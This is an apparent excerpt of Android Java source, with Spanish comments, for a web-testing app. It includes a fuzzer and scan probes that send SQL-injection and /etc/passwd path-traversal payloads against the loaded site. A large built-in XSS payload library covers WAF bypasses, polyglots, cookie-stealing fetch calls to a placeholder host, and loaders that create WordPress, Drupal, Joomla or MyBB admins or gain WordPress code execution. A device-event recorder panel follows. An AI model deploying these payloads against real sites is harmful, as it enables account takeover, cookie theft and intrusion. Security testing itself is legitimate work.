    private void intruderAttackOnce(String base, IntruderAttack attack, int total, java.util.concurrent.atomic.AtomicInteger done) {
        String[] res = intruderSend(base, attack.values);
        int code, length, ms;
        try { code = Integer.parseInt(res[0]); } catch (Exception e) { code = -1; }
        try { length = Integer.parseInt(res[1]); } catch (Exception e) { length = -1; }
        try { ms = Integer.parseInt(res[2]); } catch (Exception e) { ms = -1; }
        String body = res[3] == null ? "" : res[3];
        String lower = body.toLowerCase(java.util.Locale.ROOT);
        java.util.ArrayList<String> flags = new java.util.ArrayList<>();
        boolean rawReflected = false;
        for (String v : attack.values.values()) {
            if (body.contains(v)) { flags.add("REFLEJADO"); rawReflected = true; break; }
        }
        if (!rawReflected) {
            for (String v : attack.values.values()) {
                if (body.contains(Uri.encode(v))) { flags.add("REFLEJADO"); break; }
            }
        }
        if (containsSqlError(lower)) flags.add("ERROR SQL");
        if (lower.contains("root:") && lower.contains("/bin/bash")) flags.add("TRAVERSAL");
        if (code != intruderBaselineStatus || length != intruderBaselineLength) flags.add("≠ base");
        final String row = attack.index + ". " + (flags.isEmpty() ? "" : ("[" + String.join(" ", flags) + "] ")) + attack.label + " → HTTP " + code + " · " + length + " B · " + ms + " ms";
        termPrint("$ fuzz " + row, flags.isEmpty() ? Color.rgb(215, 220, 230) : Color.rgb(255, 205, 100));
        final int n = done.incrementAndGet();
        runOnUiThread(() -> {
            synchronized (intruderResults) { intruderResults.add(new String[]{row}); }
            intruderStatus = "Atacando " + n + "/" + total + "…";
            if (activePanel.equals("REPETIDOR")) renderNow();
        });
        if (flags.contains("REFLEJADO") || flags.contains("ERROR SQL") || flags.contains("TRAVERSAL")) {
            // v3.4: alinea el Intruso con la regla de evidencia de
            // v3.3. Un reflejo solo nunca es [ALTO]: sin codificar
            // es [MEDIO], solo codificado es [INFO]. Un error SQL
            // o contenido de ruta es evidencia, no ejecución: [MEDIO].
            final boolean fRaw = rawReflected;
            final String sev;
            final String what;
            if (flags.contains("TRAVERSAL")) { sev = "[MEDIO]"; what = "devuelve contenido de ruta"; }
            else if (flags.contains("ERROR SQL")) { sev = "[MEDIO]"; what = "devuelve error de base de datos"; }
            else if (fRaw) { sev = "[MEDIO]"; what = "refleja el payload sin codificar"; }
            else { sev = "[INFO]"; what = "refleja el payload solo codificado"; }
            final String finding = sev + " Intruso (" + intruderMode + "): " + attack.label + " " + what;
            runOnUiThread(() -> intruderFindings.add(finding));
        }
    }

    private void runScanProbes(String kind) {
        String url = webView.getUrl();
        if (url == null) { if (scanRunning) advanceScanIfCurrent(kind); return; }
        final String target = url;
        final String ua = webView.getSettings().getUserAgentString();
        termPrint("$ sonda " + kind + " → " + shortUrl(target), NEON_BLUE);
        new Thread(() -> {
            java.util.ArrayList<String> targets = new java.util.ArrayList<>();
            for (String p : coverageGetParams) targets.add("get:" + p);
            for (String f : coverageFormFields) {
                String[] parts = f.split("\\|", -1);
                if (parts.length >= 3 && "POST".equals(parts[2])) targets.add("post:" + parts[0] + ":" + parts[1]);
            }
            java.util.ArrayList<String> found = new java.util.ArrayList<>();
            int tested = 0;
            for (String target2 : targets) {
                if (tested >= 2) break;
                tested++;
                if (kind.equals("sqli")) {
                    String r1 = probeOnce(target2, "'", "sqli", target, ua);
                    if (r1 != null) found.add(r1);
                    String r2 = probeOnce(target2, "' OR '1'='1", "sqli", target, ua);
                    if (r2 != null) found.add(r2);
                } else if (kind.equals("traversal")) {
                    String r = probeOnce(target2, "../../../../etc/passwd", "traversal", target, ua);
                    if (r != null) found.add(r);
                } else if (kind.equals("redirect")) {
                    String r = probeOnce(target2, "https://example.com", "redirect", target, ua);
                    if (r != null) found.add(r);
                }
                try { Thread.sleep(300); } catch (InterruptedException ignored) { }
            }
            final java.util.ArrayList<String> fFound = found;
            runOnUiThread(() -> {
                for (String f : fFound) { addScanFindingKeyed(f, f); termPrint("→ " + f, Color.rgb(255, 205, 100)); }
                if (fFound.isEmpty()) termPrint("→ " + kind + ": sin hallazgos", Color.rgb(215, 220, 230));
                if (scanRunning) advanceScanIfCurrent(kind);
            });
        }).start();
    }

    private String probeOnce(String target, String payload, String kind, String url, String ua) {
        try {
            String method = "GET";
            String reqUrl = url;
            byte[] bodyBytes = new byte[0];
            if (target.startsWith("get:")) {
                String name = target.substring(4);
                reqUrl = Uri.parse(url).buildUpon().appendQueryParameter(name, payload).build().toString();
            } else if (target.startsWith("post:")) {
                String[] parts = target.split(":", 3);
                method = "POST";
                String field = parts.length >= 3 ? parts[2] : "q";
                String bodyStr = java.net.URLEncoder.encode(field, "UTF-8") + "=" + java.net.URLEncoder.encode(payload, "UTF-8");
                bodyBytes = bodyStr.getBytes(java.nio.charset.StandardCharsets.UTF_8);
            } else return null;
            java.net.HttpURLConnection conn = (java.net.HttpURLConnection) new java.net.URL(reqUrl).openConnection();
            conn.setConnectTimeout(8000);
            conn.setReadTimeout(10000);
            conn.setRequestMethod(method);
            conn.setRequestProperty("User-Agent", ua);
            if (kind.equals("redirect")) conn.setInstanceFollowRedirects(false);
            else conn.setInstanceFollowRedirects(true);
            if (bodyBytes.length > 0) {
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
                conn.setFixedLengthStreamingMode(bodyBytes.length);
                java.io.OutputStream out = conn.getOutputStream();
                out.write(bodyBytes);
                out.close();
            }
            int code = conn.getResponseCode();
            String location = conn.getHeaderField("Location");
            java.io.InputStream in;
            try { in = conn.getInputStream(); } catch (Exception e) { in = conn.getErrorStream(); }
            String body = "";
            if (in != null) {
                java.io.ByteArrayOutputStream buf = new java.io.ByteArrayOutputStream();
                byte[] chunk = new byte[8192];
                int read, total = 0;
                while ((read = in.read(chunk)) != -1 && total < 64 * 1024) { buf.write(chunk, 0, read); total += read; }
                in.close();
                body = new String(buf.toByteArray(), java.nio.charset.StandardCharsets.UTF_8);
            }
            conn.disconnect();
            String lower = body.toLowerCase(java.util.Locale.ROOT);
            // v3.3 (B): "posible" no es confirmado: MEDIO, no ALTO.
            // ALTO queda reservado a ejecución JS con alert capturado.
            if (kind.equals("sqli") && containsSqlError(lower)) {
                return "[MEDIO] Posible SQLi en " + target + " con «" + shortPayload(payload) + "» (error de base de datos en la respuesta)";
            } else if (kind.equals("traversal") && lower.contains("root:") && lower.contains("/bin/bash")) {
                return "[MEDIO] Posible path traversal en " + target + " (contenido de /etc/passwd en la respuesta)";
            } else if (kind.equals("redirect") && (code == 301 || code == 302 || code == 303 || code == 307 || code == 308) && location != null && location.contains("example.com")) {
                return "[MEDIO] Posible redirección abierta en " + target + " (redirige a example.com)";
            }
            return null;
        } catch (Exception ignored) {
            return null;
        }
    }

    // Biblioteca de payloads XSS (v3.0), curada de tres repositorios
    // públicos: theWeborion/xss-bypass-techniques (sin licencia declarada),
    // pgaijin66/XSS-Payloads (GPL-3.0) y hakluke/weaponised-XSS-payloads
    // (sin licencia declarada). Cada fila: {categoría, etiqueta, payload}.
    // Etiqueta vacía = dispara alert al ejecutarse; "clic"/"ratón"/"tecla"
    // = necesita interacción; "exfiltración..." = no dispara alert, solo
    // sirve con un servidor de escucha propio (https://TU-SERVIDOR/).
    private static final String[][] XSS_LIBRARY = {
        {"Eventos poco comunes", "", "<video src=x onerror=alert(document.domain)>"},
        {"Eventos poco comunes", "", "<audio src=x onerror=alert(document.domain)>"},
        {"Eventos poco comunes", "", "<body onload=alert(document.domain)>"},
        {"Eventos poco comunes", "", "<input onfocus=alert(document.domain) autofocus>"},
        {"Eventos poco comunes", "", "<input onblur=alert(document.domain) autofocus><input autofocus>"},
        {"Eventos poco comunes", "", "<select autofocus onfocus=alert(document.domain)>"},
        {"Eventos poco comunes", "", "<textarea autofocus onfocus=alert(document.domain)>"},
        {"Eventos poco comunes", "", "<input type=\"date\" autofocus onfocus=alert(document.domain)>"},
        {"Eventos poco comunes", "", "<marquee onstart=alert(document.domain)>"},
        {"Eventos poco comunes", "", "<frameset onload=alert(document.domain)>"},
        {"Eventos poco comunes", "", "<iframe onload=alert(document.domain)>"},
        {"Eventos poco comunes", "", "<img src=\"xx:xx\" onerror=alert(document.domain)>"},
        {"Eventos poco comunes", "", "<img src=x onerror=\"this.onerror=alert(document.domain)\">"},
        {"Eventos poco comunes", "", "<img src=\"x:alert(document.domain)\" onerror=\"eval(src)\">"},
        {"Eventos poco comunes", "", "<script>+-1-+-+alert(document.domain)</script>"},
        {"Eventos poco comunes", "tecla", "<textarea onkeyup=\"alert(document.domain)\">"},
        {"Eventos poco comunes", "ratón", "<div onmouseover=alert(document.domain)>x</div>"},
        {"Bypass de WAF", "", "JaVaScRiPt:alert(document.domain)"},
        {"Bypass de WAF", "", "java&Tab;script:alert(document.domain)"},
        {"Bypass de WAF", "", "jav&#x09;ascript:alert(document.domain)"},
        {"Bypass de WAF", "", "jav&#x0A;ascript:alert(document.domain)"},
        {"Bypass de WAF", "", "jav&#x0D;ascript:alert(document.domain)"},
        {"Bypass de WAF", "", "java&#x73;cript:alert(document.domain)"},
        {"Bypass de WAF", "", "&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(document.domain)"},
        {"Bypass de WAF", "", "javascript&colon;alert(document.domain)"},
        {"Bypass de WAF", "", "javascript&#x3A;alert(document.domain)"},
        {"Bypass de WAF", "", "javascript&#58;alert(document.domain)"},
        {"Bypass de WAF", "", "javascript://%0Aalert(document.domain)"},
        {"Bypass de WAF", "", "javascript://%0Dalert(document.domain)"},
        {"Bypass de WAF", "", "javascript:alert%60%60"},
        {"Bypass de WAF", "", "javascript:%61%6c%65%72%74%28%64%6f%63%75%6d%65%6e%74%2e%64%6f%6d%61%69%6e%29"},
        {"Bypass de WAF", "", "javascript:alert&lpar;document.domain&rpar;"},
        {"Bypass de WAF", "", "JaVaScRiPt&#58;alert(document.domain)"},
        {"Bypass de WAF", "", "<ScRiPt>alert(document.domain)</ScRiPt>"},
        {"Bypass de WAF", "", "<script >alert(document.domain)</script>"},
        {"Bypass de WAF", "", "<script /*%00*/>/*%00*/alert(document.domain)/*%00*/</script /*%00*/"},
        {"Bypass de WAF", "", "<scr<script>ipt>alert(document.domain)</scr</script>ipt>"},
        {"Bypass de WAF", "", "<IMG SRC=javascript:alert(document.domain)>"},
        {"Bypass de WAF", "", "<img src=\"javascript:alert(document.domain)\">"},
        {"Bypass de WAF", "", "<img src=javascript:alert(document.domain)>"},
        {"Bypass de WAF", "", "<img src=JaVaScRiPt:alert(document.domain)>"},
        {"Bypass de WAF", "", "<img src=\" &#14;  javascript:alert(document.domain);\">"},
        {"Bypass de WAF", "", "<img src=javascrscriptipt:alert(document.domain)>"},
        {"Bypass de WAF", "", "<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;>"},
        {"Bypass de WAF", "", "<IMG SRC=&#x6A&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x70&#x74&#x3A&#x61&#x6C&#x65&#x72&#x74&#x28&#x27&#x58&#x53&#x53&#x27&#x29>"},
        {"Bypass de WAF", "", "%253cscript%253ealert(document.domain)%253c/script%253e"},
        {"Bypass de WAF", "", "+ADw-script+AD4-alert(document.domain)+ADw-/script+AD4-"},
        {"Bypass de WAF", "", "<script>a=/XSS/alert(a.source)</script>"},
        {"Bypass de WAF", "", "\\\\\";alert(document.domain);//"},
        {"Bypass de WAF", "", "';alert(String.fromCharCode(88,83,83))//"},
        {"Bypass de WAF", "", "<script>alert(String.fromCharCode(88,83,83))</script>"},
        {"Bypass de WAF", "ratón", "&#34;&#62;<h1 onmouseover='\\u0061lert(document.domain)'>"},
        {"Bypass de WAF", "", "<iframe %00 src=\"&Tab;javascript:alert(document.domain)&Tab;\"%00>"},
        {"Bypass de WAF", "", "with(document)alert(cookie)"},
        {"Sin etiquetas", "clic", "<a href=\"javascript:alert(document.domain)\">x</a>"},
        {"Sin etiquetas", "clic", "<a href=\"jAvAsCrIpT:alert(document.domain)\">x</a>"},
        {"Sin etiquetas", "clic", "<a href=\"javascript&#58;alert(document.domain)\">x</a>"},
        {"Sin etiquetas", "clic", "<a href=\"data:text/html;base64,PHN2Zy9vbmxvYWQ9YWxlcnQoMik+\">x</a>"},
        {"Sin etiquetas", "clic", "<a href=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">x</a>"},
        {"Sin etiquetas", "clic", "<form><button formaction=\"javascript:alert(document.domain)\">x</button></form>"},
        {"Sin etiquetas", "clic", "<form action=\"javascript:alert(document.domain)\"><input type=\"submit\"></form>"},
        {"Sin etiquetas", "", "<meta http-equiv=\"refresh\" content=\"0;url=javascript:alert(document.domain)\">"},
        {"Sin etiquetas", "", "<meta content=\"&NewLine; 1 &NewLine;; JAVASCRIPT&colon; alert(document.domain)\" http-equiv=\"refresh\">"},
        {"Sin etiquetas", "", "<meta http-equiv=\"refresh\" content=\"0;url=data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4K\">"},
        {"Sin etiquetas", "", "<iframe src=\"javascript:alert(document.domain)\">"},
        {"Sin etiquetas", "", "<iframe src=javascript:alert(document.domain)>"},
        {"Sin etiquetas", "", "<iframe src=\"data:text/html;base64,PGJvZHkgb25sb2FkPWFsZXJ0KDEpPg==\">"},
        {"Sin etiquetas", "", "<script src=\"data:text/javascript,alert(document.domain)\"></script>"},
        {"Sin etiquetas", "", "<script/src=&#100&#97&#116&#97:text/&#x6a&#x61&#x76&#x61&#x73&#x63&#x72&#x69&#x000070&#x074,&#x0061;&#x06c;&#x0065;&#x00000072;&#x00074;(1)></script>"},
        {"SVG y mXSS", "", "<svg><script>alert(document.domain)</script></svg>"},
        {"SVG y mXSS", "", "<svg xmlns=\"http://www.w3.org/2000/svg\"><script>alert(document.domain)</script></svg>"},
        {"SVG y mXSS", "", "<svg><script xlink:href=\"data:text/javascript,alert(document.domain)\"></script></svg>"},
        {"SVG y mXSS", "", "<svg><script>//&NewLine;alert(document.domain);</script></svg>"},
        {"SVG y mXSS", "", "<svg><style>{font-family:'<iframe onload=alert(document.domain)>'}</style></svg>"},
        {"SVG y mXSS", "clic", "<math><mi//xlink:href=\"data:x,<script>alert(document.domain)</script>\">"},
        {"SVG y mXSS", "", "<iframe src=\"data:text/html,<svg onload=alert(document.domain)>\">"},
        {"SVG y mXSS", "", "<object data=\"data:text/html;base64,PHN2Zy9vbmxvYWQ9YWxlcnQoMik+\"></object>"},
        {"SVG y mXSS", "", "<svg><script 'AQuickBrownFoxJumpsOverTheLazyDog'>alert(document.domain)</script></svg>"},
        {"SVG y mXSS", "", "<iframe srcdoc=\"<svg onload=alert(document.domain)>\">"},
        {"Polyglots", "", "\";alert(String.fromCharCode(88,83,83))//\\\";alert(String.fromCharCode(88,83,83))//\\\";alert(String.fromCharCode(88,83,83))//--></SCRIPT>\">'><SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>"},
        {"Polyglots", "", "<\"';alert(String.fromCharCode(88,83,83))//\\';alert(String.fromCharCode(88,83,83))//\";alert(String.fromCharCode(88,83,83))//\\\";alert(String.fromCharCode(88,83,83))//--></SCRIPT>\">'><SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>"},
        {"Polyglots", "", "<!--<img src=\"--><img src=x onerror=alert(document.domain)//\">"},
        {"Polyglots", "", "<![><img src=\"]><img src=x onerror=alert(document.domain)//\">"},
        {"Polyglots", "", "<? foo=\"><script>alert(document.domain)</script>\">"},
        {"Polyglots", "", "<! foo=\"><script>alert(document.domain)</script>\">"},
        {"Polyglots", "", "</ foo=\"><script>alert(document.domain)</script>\">"},
        {"Polyglots", "", "<% foo><x foo=\"%><script>alert(document.domain)</script>\">"},
        {"Polyglots", "", "<? foo=\"><x foo='?><script>alert(document.domain)</script>'>\">"},
        {"Polyglots", "", "<! foo=\"[[[Inception]]]\"><x foo=\"]foo><script>alert(document.domain)</script>\">"},
        {"Polyglots", "", "<style><img src=\"</style><img src=x onerror=alert(document.domain)//\">"},
        {"Polyglots", "", "</title><img src=x onerror=alert(document.domain)>"},
        {"Polyglots", "", "\"><img src=x onerror=alert(document.domain)>"},
        {"Polyglots", "", "<script x>alert(document.domain)</script 1=2>"},
        {"Polyglots", "", "<script ~~~>alert(document.domain)</script ~~~>"},
        {"Polyglots", "", "<script ^__^>alert(String.fromCharCode(49))</script ^__^>"},
        {"Polyglots", "", "<script itworksinallbrowsers>/*<script* */alert(document.domain)</script"},
        {"Polyglots", "", "<script /***/>/***/alert(document.domain)/***/</script /***/>"},
        {"Exfiltración", "exfiltración", "<script src=\"https://TU-SERVIDOR/x.js\"></script>"},
        {"Exfiltración", "exfiltración", "<script>fetch(\"https://TU-SERVIDOR/?c=\"+document.cookie)</script>"},
        {"Exfiltración", "exfiltración", "<script>fetch(\"https://TU-SERVIDOR/?c=\".concat(document.cookie))</script>"},
        {"Exfiltración", "exfiltración", "<script>fetch([\"https://TU-SERVIDOR/?c=\",document.cookie].join())</script>"},
        {"Exfiltración", "exfiltración", "<script>fetch(`https://TU-SERVIDOR/?c=${document.cookie}`)</script>"},
        {"Exfiltración", "exfiltración", "<script>document.location=\"https://TU-SERVIDOR/?c=\"+document.cookie</script>"},
        {"Exfiltración", "exfiltración", "<script>window.location.assign(\"https://TU-SERVIDOR/?c=\"+document.cookie)</script>"},
        {"Exfiltración", "exfiltración", "<script>fetch(\"https://TU-SERVIDOR/?c=\"+doc\\u0075ment.cookie)</script>"},
        {"Exfiltración", "exfiltración", "<script>fetch(\"https://TU-SERVIDOR/?c=\"+window[\"doc\"+\"ument\"][\"cookie\"])</script>"},
        {"Exfiltración", "exfiltración", "<script>fetch(\"https://TU-SERVIDOR/?c=\"+document['cookie'])</script>"},
        {"Exfiltración", "exfiltración", "<script>var s=document.createElement('script');s.src='https://TU-SERVIDOR/payload.js';document.body.appendChild(s)</script>"},
        {"Exfiltración", "exfiltración", "<script>var c=function(){a()};var s=document.createElement('script');s.src='https://TU-SERVIDOR/payload.js';s.onreadystatechange=c;document.body.appendChild(s)</script>"},
        {"Contexto atributo", "", "\"><svg onload=alert(document.domain)>"},
        {"Contexto atributo", "ratón", "' onmouseover=alert(document.domain)"},
        {"Contexto atributo", "", "\"><script>alert(document.domain)</script>"},
        {"Contexto atributo", "", "&#34;&#62;<svg onload=alert(document.domain)>"},
        {"Contexto atributo", "", "x\" onfocus=alert(document.domain) autofocus=\""},
        {"Contexto script / CSS", "", "\";alert(document.domain);//"},
        {"Contexto script / CSS", "", "';\\u0061lert(document.domain);//"},
        {"Contexto script / CSS", "", "</script><svg onload=alert(document.domain)>"},
        {"Contexto script / CSS", "", "</script><img src=x onerror=alert(document.domain)>"},
        {"Contexto script / CSS", "", "1;alert(document.domain)//"},
        {"Contexto script / CSS", "exfiltración", "</script><script src=\"https://TU-SERVIDOR/x.js\"></script>"},
        {"Cargadores y escalado", "exfiltración: WP, crea usuario admin; requiere sesión de administrador", "<script src=\"https://TU-SERVIDOR/wordpress_create_admin_user.js\"></script>"},
        {"Cargadores y escalado", "exfiltración: WP, crea un post; requiere sesión de autor/admin", "<script src=\"https://TU-SERVIDOR/wordpress_create_post.js\"></script>"},
        {"Cargadores y escalado", "exfiltración: Drupal, crea usuario admin; requiere sesión de administrador", "<script src=\"https://TU-SERVIDOR/drupal_create_admin_user.js\"></script>"},
        {"Cargadores y escalado", "exfiltración: Joomla, crea usuario admin; requiere sesión de administrador", "<script src=\"https://TU-SERVIDOR/joomla_create_admin_user.js\"></script>"},
        {"Cargadores y escalado", "exfiltración: MyBB, crea usuario admin; requiere sesión de administrador", "<script src=\"https://TU-SERVIDOR/mybb_create_admin_user.js\"></script>"},
        {"Cargadores y escalado", "exfiltración: WP, RCE vía editor de temas; requiere jQuery en la página y sesión de administrador", "<script>jQuery.getScript('https://TU-SERVIDOR/wordpress_rce.js',function(){main()})</script>"},
        {"Cargadores y escalado", "exfiltración: plantilla iframe-CSRF; hay que poner la URL real y el formulario destino", "<script>var f=document.createElement('iframe');f.onload=function(){var d=f.contentDocument;d.querySelector('form').submit()};f.src='/ruta/sensible';document.body.append(f)</script>"},
    };

    private String libraryCategory = "Bypass de WAF";

    private java.util.ArrayList<String> xssLibraryCategories() {
        java.util.ArrayList<String> out = new java.util.ArrayList<>();
        for (String[] row : XSS_LIBRARY) if (!out.contains(row[0])) out.add(row[0]);
        return out;
    }

    private java.util.ArrayList<String[]> xssLibraryByCategory(String category) {
        java.util.ArrayList<String[]> out = new java.util.ArrayList<>();
        for (String[] row : XSS_LIBRARY) if (row[0].equals(category)) out.add(row);
        return out;
    }

    private java.util.ArrayList<String> xssLibraryAlertPayloads() {
        java.util.ArrayList<String> out = new java.util.ArrayList<>();
        for (String[] row : XSS_LIBRARY) if (!row[1].startsWith("exfiltración")) out.add(row[2]);
        return out;
    }

    private String firstLibraryPayload(String category) {
        for (String[] row : XSS_LIBRARY) if (row[0].equals(category)) return row[2];
        return "<img src=x onerror=alert(document.domain)>";
    }

    // ---------- Registro del dispositivo (v1.1.0, sin root) ----------
    // Línea de tiempo de eventos del propio teléfono. El registro continuo
    // lo hace DeviceRecorderService (primer plano); aquí solo se muestra,
    // se enciende/apaga por módulo y se exporta. Todo local, sin subir
    // nada; nunca se guarda el contenido de otras apps.
    private static final int DEVICE_PERM_REQUEST = 9101;

    private DeviceRegistryManager deviceManager;
    private String deviceChainStatus;

    private DeviceRegistryManager deviceManager() {
        if (deviceManager == null) deviceManager = new DeviceRegistryManager(this);
        return deviceManager;
    }

    private void deviceAudit(String action, String result) {
        try { new DeviceEventStore(this).audit(action, result); } catch (Exception ignored) { }
    }

    private void deviceShareText(String subject, String text) {
        Intent intent = new Intent(Intent.ACTION_SEND);
        intent.setType("text/plain");
        intent.putExtra(Intent.EXTRA_SUBJECT, subject);
        intent.putExtra(Intent.EXTRA_TEXT, text);
        startActivity(Intent.createChooser(intent, subject));
    }

    private String deviceEventLine(DeviceEventStore.Event e) {
        String ts = new java.text.SimpleDateFormat("HH:mm:ss", Locale.US).format(new java.util.Date(e.ts));
        String d = e.detail == null ? "" : e.detail;
        if (d.length() > 140) d = d.substring(0, 140) + "…";
        return ts + " · " + e.type + " · " + d;
    }

    private void deviceToggleModule(String module) {
        boolean on = !DeviceRecorderService.isModuleEnabled(this, module);
        DeviceRecorderService.setModuleEnabled(this, module, on);
        deviceAudit("modulo_" + module, on ? "activado" : "desactivado");
        // Si está grabando, reinicia el servicio para que los colectores
        // relean los interruptores.
        if (DeviceRecorderService.isRunning()) {
            DeviceRecorderService.stopRecording(this);
            DeviceRecorderService.startRecording(this);
        }
        renderNow();
    }

    private void deviceModuleCard(String module, String title, String desc) {
        boolean on = DeviceRecorderService.isModuleEnabled(this, module);
        addPanelText(title, Color.WHITE);
        addPanelText(desc, Color.LTGRAY);
        addPanelButton((on ? "● " : "○ ") + title + ": " + (on ? "ACTIVADO" : "desactivado"), v -> deviceToggleModule(module));
        int n = 0;
        try { n = deviceManager().count(module); } catch (Exception ignored) { }
        addPanelText(n == 0 ? "Sin eventos todavía." : n + " evento(s) registrados.", Color.rgb(215, 220, 230));
        try {
            List<DeviceEventStore.Event> last = deviceManager().recent(module, 3);
            for (DeviceEventStore.Event e : last) addPanelText("  " + deviceEventLine(e), Color.rgb(150, 155, 165));
        } catch (Exception ignored) { }
    }

    private void requestDevicePermissions() {
        ArrayList<String> want = new ArrayList<>();
        if (checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) want.add(Manifest.permission.ACCESS_FINE_LOCATION);
        if (checkSelfPermission(Manifest.permission.ACCESS_COARSE_LOCATION) != PackageManager.PERMISSION_GRANTED) want.add(Manifest.permission.ACCESS_COARSE_LOCATION);
        if (Build.VERSION.SDK_INT >= 31) {
            if (checkSelfPermission(Manifest.permission.BLUETOOTH_SCAN) != PackageManager.PERMISSION_GRANTED) want.add(Manifest.permission.BLUETOOTH_SCAN);
            if (checkSelfPermission(Manifest.permission.BLUETOOTH_CONNECT) != PackageManager.PERMISSION_GRANTED) want.add(Manifest.permission.BLUETOOTH_CONNECT);
        }
        if (Build.VERSION.SDK_INT >= 33) {
            if (checkSelfPermission(Manifest.permission.POST_NOTIFICATIONS) != PackageManager.PERMISSION_GRANTED) want.add(Manifest.permission.POST_NOTIFICATIONS);
            if (checkSelfPermission(Manifest.permission.READ_MEDIA_IMAGES) != PackageManager.PERMISSION_GRANTED) want.add(Manifest.permission.READ_MEDIA_IMAGES);
            if (checkSelfPermission(Manifest.permission.READ_MEDIA_VIDEO) != PackageManager.PERMISSION_GRANTED) want.add(Manifest.permission.READ_MEDIA_VIDEO);
            if (checkSelfPermission(Manifest.permission.READ_MEDIA_AUDIO) != PackageManager.PERMISSION_GRANTED) want.add(Manifest.permission.READ_MEDIA_AUDIO);
        } else if (checkSelfPermission(Manifest.permission.READ_EXTERNAL_STORAGE) != PackageManager.PERMISSION_GRANTED) {
            want.add(Manifest.permission.READ_EXTERNAL_STORAGE);
        }
        if (checkSelfPermission(Manifest.permission.READ_PHONE_STATE) != PackageManager.PERMISSION_GRANTED) want.add(Manifest.permission.READ_PHONE_STATE);
        if (want.isEmpty()) {
            Toast.makeText(this, "Todos los permisos en tiempo de ejecución ya están concedidos", Toast.LENGTH_SHORT).show();
            return;
        }
        requestPermissions(want.toArray(new String[0]), DEVICE_PERM_REQUEST);
    }

    private void exportInstalledAppsCsv() {
        StringBuilder out = new StringBuilder("package,version,permissions_granted\n");
        int n = 0;
        try {
            List<PackageInfo> pkgs = getPackageManager().getInstalledPackages(PackageManager.GET_PERMISSIONS);
            n = pkgs.size();
            for (PackageInfo p : pkgs) {
                StringBuilder perms = new StringBuilder();
                if (p.requestedPermissions != null) {
                    for (int i = 0; i < p.requestedPermissions.length; i++) {
                        if (p.requestedPermissionsFlags != null && i < p.requestedPermissionsFlags.length && (p.requestedPermissionsFlags[i] & PackageInfo.REQUESTED_PERMISSION_GRANTED) != 0) {
                            if (perms.length() > 0) perms.append(';');
                            perms.append(p.requestedPermissions[i].replace("android.permission.", ""));
                        }
                    }
                }
                out.append(p.packageName).append(',').append(p.versionName == null ? "" : p.versionName).append(",\"").append(perms.toString().replace("\"", "\"\"")).append("\"\n");
            }
        } catch (Exception e) {
            Toast.makeText(this, "No se pudo leer las apps instaladas: " + e.getMessage(), Toast.LENGTH_LONG).show();
            return;
        }
        deviceAudit("exportar_apps", n + " apps instaladas");
        deviceShareText("BrowserDebug · apps instaladas", out.toString());
    }

    private void snapshotPermissionsNow() {
        try {
            Map<String, String> current = new TreeMap<>();
            List<PackageInfo> pkgs = getPackageManager().getInstalledPackages(PackageManager.GET_PERMISSIONS);
            for (PackageInfo p : pkgs) {
                TreeSet<String> granted = new TreeSet<>();
                if (p.requestedPermissions != null) {
                    for (int i = 0; i < p.requestedPermissions.length; i++) {
                        if (p.requestedPermissionsFlags != null && i < p.requestedPermissionsFlags.length && (p.requestedPermissionsFlags[i] & PackageInfo.REQUESTED_PERMISSION_GRANTED) != 0) granted.add(p.requestedPermissions[i].replace("android.permission.", ""));
                    }
                }
                StringBuilder joined = new StringBuilder();
                for (String g : granted) { if (joined.length() > 0) joined.append(','); joined.append(g); }
                current.put(p.packageName, joined.toString());
            }
            DeviceEventStore st = new DeviceEventStore(this);
            List<String> changes = st.snapshotPermissions(current);
            st.audit("instantanea_permisos", changes.isEmpty() ? "sin cambios (" + current.size() + " apps)" : changes.size() + " cambio(s)");
            Toast.makeText(this, changes.isEmpty() ? "Permisos sin cambios (" + current.size() + " apps)" : changes.size() + " cambio(s) de permisos", Toast.LENGTH_SHORT).show();
        } catch (Exception e) {
            Toast.makeText(this, "No se pudo leer los permisos: " + e.getMessage(), Toast.LENGTH_LONG).show();
        }
        renderNow();
    }

    private void showDevicePanel() {
        addPanelText("Registro del dispositivo · sin root", NEON_BLUE_HEADING);
        addPanelText("Línea de tiempo de eventos del propio teléfono. Todo local, sin subir nada. Nunca se registra el contenido de otras apps: ni texto de notificaciones, ni mensajes, ni contenido de archivos, ni teclas, ni audio.", Color.LTGRAY);
        boolean rec = DeviceRecorderService.isRunning();
        int total = 0;
        try { total = deviceManager().count(null); } catch (Exception ignored) { }
        addPanelText(rec ? "● GRABANDO · " + total + " evento(s) en total" : "○ Detenido · " + total + " evento(s) en total", rec ? Color.rgb(105, 205, 150) : Color.LTGRAY);
        if (rec) {
            addPanelButton("■ Detener registro", v -> {
                DeviceRecorderService.stopRecording(this);
                deviceAudit("registro", "detenido");
                Toast.makeText(this, "Registro del dispositivo detenido", Toast.LENGTH_SHORT).show();
                renderNow();
            });
        } else {
            addPanelButton("▶ Iniciar registro", v -> {
                DeviceRecorderService.startRecording(this);
                deviceAudit("registro", "iniciado");
                Toast.makeText(this, "Registro del dispositivo iniciado", Toast.LENGTH_SHORT).show();
                renderNow();
            });
        }
        // Permisos: cada módulo va detrás de su permiso; los especiales
        // (acceso a uso, escucha de notificaciones) se conceden en Ajustes.
        addPanelText("Permisos", Color.WHITE);
        StringBuilder perm = new StringBuilder();
        perm.append("Ubicación: ").append(checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED ? "SÍ" : "no");
        perm.append(" · Uso de apps: ").append(DeviceRecorderService.isUsageAccessGranted(this) ? "SÍ" : "no");
        perm.append(" · Notificaciones: ").append(DeviceRecorderService.isNotificationListenerEnabled(this) ? "SÍ" : "no");
        addPanelText(perm.toString(), Color.rgb(215, 220, 230));
        addPanelButton("Pedir permisos (ubicación, Bluetooth, medios, teléfono)", v -> requestDevicePermissions());
